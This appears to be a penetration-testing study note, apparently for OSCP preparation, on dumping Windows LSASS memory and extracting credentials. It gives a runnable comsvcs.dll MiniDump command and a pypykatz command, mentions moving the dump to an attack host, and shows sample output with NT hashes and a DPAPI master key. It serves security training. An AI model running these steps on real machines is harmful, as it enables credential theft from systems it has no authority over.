---
title: Attacking LSASS
type: note
permalink: oscp/techniques/password-cracking/attacking-lsass
---

## Overview

- Responsible for enforcing security policies, handling user auth, and storing sensitive credentials in memory
![[Pasted image 20261227181426.png]]

- After logging in, LSASS:
	  1) Caches credentials locally in memory
	  2) Creates an access token
	  3) Enforces Security Policies
	  4) Writes to windows' security log

---

## Dumping LSASS process memory

#### Using Task Manager
![[Pasted image 20261227182731.png]]

1) Open task manager
2) Select Processes
3) Find and right click *Local Security Authority Process*
4) Select *Create Dump File*

- After doing the above steps a file called `lsass.DMP` is saved to `%temp%` 
	- This can be transferred to attack host
#### Rundll32.exe & Comsvcs.dll method

#### 1) Find PID of `lsass.exe` in Command prompt
```cmd
tasklist /svc
```
- `Get-Process lsass` can be used in Powershell

#### 2) Create a dump file using Powershell
```powershell
rundll32 C:\windows\system32\comsvcs.dll, MiniDump <PID OF LSASS> C:\lsass.dmp full
```

- From here transfer the `lsass.dmp` file to attack host using impacket's `smbserver.py`

---

## Using Pypykatz to extract credentials

#### Running `pypykatz`
```bash
pypykatz lsa minidump <PATH TO LSASS.DMP>
```

#### Useful info from dump using `pypykatz`
```bash
sid S-1-5-21-4019466498-1700476312-3544718034-1001
luid 1354633
    == MSV ==
        Username: bob
        Domain: DESKTOP-33E7O54
        LM: NA
        NT: 64f12cddaa88057e06a81b54e73b949b
        SHA1: cba4e545b7ec918129725154b29f055e4cd5aea8
        DPAPI: NA
```
- This is a *MSV* dump that shows an active logon session with hashes

```bash
  == WDIGEST [14ab89]==
        username bob
        domainname DESKTOP-33E7O54
        password None
        password (hex)
```
- This is `WDIGEST` which is shows password in clear-text if enabled
- Modern OS have WDIGEST disabled

```bash
  == DPAPI [14ab89]==
        luid 1354633
        key_guid 3e1d1091-b792-45df-ab8e-c66af044d69b
        masterkey e8bc2faf77e7bd1891c0e49f0dea9d447a491107ef5b25b9929071f68db5b0d55bf05df5a474d9bd94d98be4b4ddb690e6d8307a86be6f81be0d554f195fba92
        sha1_masterkey 52e758b6120389898f7fae553ac8172b43221605
```
- This is `DPAPI` which can show a master key that can be used to decrypt secrets of each application using DPAPI
